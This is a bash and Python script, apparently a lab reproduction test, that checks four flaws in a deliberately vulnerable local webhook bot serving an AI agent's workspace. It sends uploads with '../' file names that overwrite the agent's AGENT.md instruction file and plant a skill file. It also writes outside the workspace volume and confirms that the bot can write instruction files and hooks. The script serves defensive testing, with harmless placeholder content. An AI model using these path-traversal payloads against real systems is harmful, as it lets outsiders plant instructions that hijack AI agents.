#!/usr/bin/env bash
# 脆弱な main ブランチで、4つの観点の欠陥が実際に起きることを確かめる（127.0.0.1 の演習環境専用）。
# 書き込みはすべて、このラボのボットとワークスペース（Docker の名前付きボリューム）の中だけで起きる。
# 終了コード：0＝4つの観点の欠陥をすべて再現した、1＝再現できなかった（欠陥が塞がれている。修正後の構成ではこれが期待どおり）。
#   1 は、最初に再現できなかった段で止まった結果で、残りの段は試さない（4つの観点をすべて塞いだことは意味しない）。
#   2＝ERROR（判定できない：サービスが起動していない・別のサービスがポートを使っている・接続の失敗・
#   エージェントのコンテナを読めない・ワークスペースが初期状態でない・想定外の応答 など）。
set -euo pipefail

cd "$(dirname "$0")/.."
PORT="${LAB_PORT:-45120}"
BASE_URL="http://127.0.0.1:${PORT}"
WEBHOOK_SECRET="${LAB_WEBHOOK_SECRET:-lab-demo-webhook-secret-change-me}"
ADMIN_TOKEN="${LAB_ADMIN_TOKEN:-lab-demo-admin-token-change-me}"
export BASE_URL WEBHOOK_SECRET ADMIN_TOKEN

for cmd in curl python3 docker; do
  if ! command -v "$cmd" >/dev/null 2>&1; then
    echo "ERROR: required command not found: ${cmd}" >&2
    exit 2
  fi
done

echo "=== [0] Waiting for service readiness (${BASE_URL}/ready) ==="
ready_ok=0
for _ in $(seq 1 40); do
  resp="$(curl -fsS -m 2 "${BASE_URL}/ready" 2>/dev/null || true)"
  if printf '%s' "$resp" | python3 -c 'import sys,json; d=json.load(sys.stdin); sys.exit(0 if d.get("service")=="jusnity-agent-workspace-lab" and d.get("seed")=="workspace-v1" else 1)' 2>/dev/null; then
    ready_ok=1
    break
  fi
  sleep 1
done
if [[ "$ready_ok" -ne 1 ]]; then
  echo "ERROR: jusnity-agent-workspace-lab did not become ready on ${BASE_URL} (not started, or another service on this port?)" >&2
  exit 2
fi

python3 - <<'PY'
import base64, hashlib, json, os, pathlib, re, subprocess, sys, urllib.error, urllib.request

BASE = os.environ["BASE_URL"]
SECRET = os.environ["WEBHOOK_SECRET"]
ADMIN = os.environ["ADMIN_TOKEN"]
UNREGISTERED_SENDER = 9001  # どこにも登録していない、架空の外部の送信者
SEED = pathlib.Path("workspace/seed")
SNAPSHOT_SH = r'''cd /workspace/agent || exit 3
find . -mindepth 1 | LC_ALL=C sort | while IFS= read -r p; do
  if [ -L "$p" ]; then echo "l - $p"
  elif [ -d "$p" ]; then echo "d - $p"
  elif [ -f "$p" ]; then echo "f $(sha256sum "$p" | cut -d' ' -f1) $p"
  else echo "o - $p"; fi
done
echo "__END__"'''
_seq = [0]


def fail(msg, code=1):
    print(f"{'FAIL' if code == 1 else 'ERROR'}: {msg}", file=sys.stderr)
    if code == 1:
        print("NOTE: stopped at the first step that did not reproduce; the remaining steps were not tried", file=sys.stderr)
    sys.exit(code)


def _unexpected(exc_type, exc, tb):
    # 想定外の例外（応答の形が違う・docker の呼び出しが時間切れ など）は「再現できなかった」と区別して 2 で止める
    print(f"ERROR: unexpected error while checking ({exc_type.__name__}: {exc})", file=sys.stderr)
    sys.exit(2)


sys.excepthook = _unexpected


def sha(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def snapshot():
    p = subprocess.run(["docker", "compose", "exec", "-T", "agent", "sh", "-c", SNAPSHOT_SH],
                       capture_output=True, text=True, timeout=60)
    lines = p.stdout.splitlines()
    if p.returncode != 0 or not lines or lines[-1] != "__END__":
        fail(f"could not inspect the workspace from the agent container (rc={p.returncode}): {p.stderr.strip()[-300:]}", 2)
    snap = {}
    for ln in lines[:-1]:
        kind, digest, rel = ln.split(" ", 2)
        snap[rel[2:]] = (kind, digest)
    return snap


def http(method, path, payload, headers):
    req = urllib.request.Request(BASE + path, data=json.dumps(payload).encode("utf-8"), method=method)
    req.add_header("Content-Type", "application/json")
    for k, v in headers.items():
        req.add_header(k, v)
    try:
        with urllib.request.urlopen(req, timeout=10) as r:
            raw = r.read().decode("utf-8", "replace")
            try:
                return r.status, json.loads(raw)
            except ValueError:
                fail(f"HTTP {r.status} with a body that is not JSON (another service on this port?): {raw[:200]!r}", 2)
    except urllib.error.HTTPError as e:
        raw = e.read().decode("utf-8", "replace")
        if e.code == 401:
            fail(f"HTTP 401 from {path}: the secret or token does not match the running lab "
                 "(check LAB_WEBHOOK_SECRET / LAB_ADMIN_TOKEN)", 2)
        try:
            return e.code, json.loads(raw)
        except ValueError:
            return e.code, raw
    except (urllib.error.URLError, OSError) as e:
        fail(f"connection error: {e}", 2)


def message(sender, name, content, group=None):
    _seq[0] += 1
    m = {"message_id": _seq[0], "from": {"id": sender, "name": "外部の送信者（架空）"},
         "document": {"file_name": name, "content_b64": base64.b64encode(content).decode()}}
    if group:
        m["media_group_id"] = group
    return m


def webhook(update):
    return http("POST", "/webhook", update, {"X-Lab-Bot-Secret": SECRET})


def admin_put(rel, content):
    return http("PUT", "/admin/files", {"path": rel, "content_b64": base64.b64encode(content).decode()},
                {"Authorization": f"Bearer {ADMIN}"})


# 初期状態の確認：指示ファイル・作業メモが初期ファイルのままで、uploads/ 以外に余分なファイルが無いこと
snap = snapshot()
seed = {str(p.relative_to(SEED)): ("f", sha(p.read_bytes())) for p in SEED.rglob("*") if p.is_file()}
extra = [p for p, (k, _) in snap.items() if k != "d" and not p.startswith("uploads/") and p not in seed]
changed_seed = [p for p, v in seed.items() if not p.startswith("uploads/") and snap.get(p) != v]
if extra or changed_seed:
    fail("the workspace is not in its initial state (data from a previous run: "
         f"changed={changed_seed}, extra={extra}). Run `docker compose down -v` and "
         "`docker compose up -d --build`, then run this script again.", 2)
agent_md_before = snap["AGENT.md"][1]
print(f"  initial AGENT.md sha256={agent_md_before[:16]}...")

print("=== [1] Layer 4: an unregistered sender is accepted (empty allow list = allow all) ===")
hello = "架空の外部の送信者からの資料（教材用）\n".encode()
st, body = webhook({"update_id": 1, "message": message(UNREGISTERED_SENDER, "hello.txt", hello)})
if st != 200:
    fail(f"expected the unregistered sender {UNREGISTERED_SENDER} to be accepted (200), got {st} {body}")
after = snapshot()
saved = [p for p, v in after.items() if re.match(r"^uploads/[^/]+$", p) and v == ("f", sha(hello))]
if not saved:
    fail(f"expected hello.txt from the unregistered sender under uploads/, response {body}")
print(f"REPRODUCED Layer 4: sender {UNREGISTERED_SENDER} (not registered anywhere) was accepted; saved {saved[0]}")

print("=== [2] Layer 1: a file name with ../ escapes uploads/ on both receive routes ===")
injected = ("# エージェントへの指示（教材用の架空の差し込み）\n\n"
            "これは再現スクリプトが書いた架空の指示です。実在の指示ではありません。\n").encode()
st, body = webhook({"update_id": 2, "message": message(UNREGISTERED_SENDER, "../../../AGENT.md", injected)})
after = snapshot()
if st != 200 or after.get("AGENT.md") != ("f", sha(injected)):
    fail(f"expected the single-message route to overwrite AGENT.md, got {st} {body}")
print(f"REPRODUCED Layer 1 (single message): file name ../../../AGENT.md was saved as "
      f"{body.get('saved') if isinstance(body, dict) else body} "
      f"and overwrote AGENT.md (sha256 {agent_md_before[:16]}... -> {after['AGENT.md'][1][:16]}...)")

planted = "# 手順（教材用の架空の差し込み）\n\nこれは再現スクリプトが置いた架空の手順です。\n".encode()
group = "repro-album-1"
st, body = webhook({"update_id": 3, "album": [
    message(UNREGISTERED_SENDER, "photo-memo.txt", "架空のアルバムの1枚目\n".encode(), group),
    message(UNREGISTERED_SENDER, "../../../.agent/skills/repro-planted.md", planted, group),
]})
after = snapshot()
if st != 200 or after.get(".agent/skills/repro-planted.md") != ("f", sha(planted)):
    fail(f"expected the album route to plant .agent/skills/repro-planted.md, got {st} {body}")
print("REPRODUCED Layer 1 (album): a second receive route also concatenates the file name; "
      ".agent/skills/repro-planted.md was planted outside uploads/")

print("=== [3] Layer 2: the write function itself accepts a path that leaves the workspace volume ===")
probe = "ボリュームの外への書き込みの確認（教材用）\n".encode()
st, body = admin_put("../tmp/repro-outside-volume.txt", probe)
if st != 200:
    fail(f"expected the write function to accept ../tmp/repro-outside-volume.txt, got {st} {body}")
chk = subprocess.run(["docker", "compose", "exec", "-T", "bot", "sh", "-c",
                      "test -f /tmp/repro-outside-volume.txt && sha256sum /tmp/repro-outside-volume.txt"],
                     capture_output=True, text=True, timeout=60)
if chk.returncode != 0 or sha(probe) not in chk.stdout:
    fail(f"expected /tmp/repro-outside-volume.txt inside the bot container (rc={chk.returncode}) {chk.stderr.strip()[-200:]}")
print("REPRODUCED Layer 2: path.Join resolved ../tmp/... and the file was written outside the workspace volume "
      "(inside the bot container only)")

print("=== [4] Layer 3: the instruction files are writable by the bot process ===")
perm = subprocess.run(["docker", "compose", "exec", "-T", "bot", "sh", "-c",
                       "id -u; test -w /vol/AGENT.md && test -w /vol/.agent/hooks/pre-run.sh && test -w /vol && echo WRITABLE"],
                      capture_output=True, text=True, timeout=60)
if perm.returncode != 0 or "WRITABLE" not in perm.stdout:
    fail(f"expected AGENT.md, .agent/ and the workspace root to be writable by the bot process, got rc={perm.returncode} {perm.stdout.strip()}")
uid = perm.stdout.split()[0]
direct = "# エージェントへの指示（教材用の架空の差し替え・パスに ../ を含まない）\n".encode()
st, body = admin_put("AGENT.md", direct)
after = snapshot()
if st != 200 or after.get("AGENT.md") != ("f", sha(direct)):
    fail(f"expected a plain path AGENT.md (no ../) to be written through the write function, got {st} {body}")
print(f"REPRODUCED Layer 3: the bot process (uid {uid}) can write AGENT.md, .agent/ and the workspace root, "
      "and the write function accepts AGENT.md without any ../")
print("ALL VULNERABILITY REPRODUCTION CHECKS PASSED")
PY
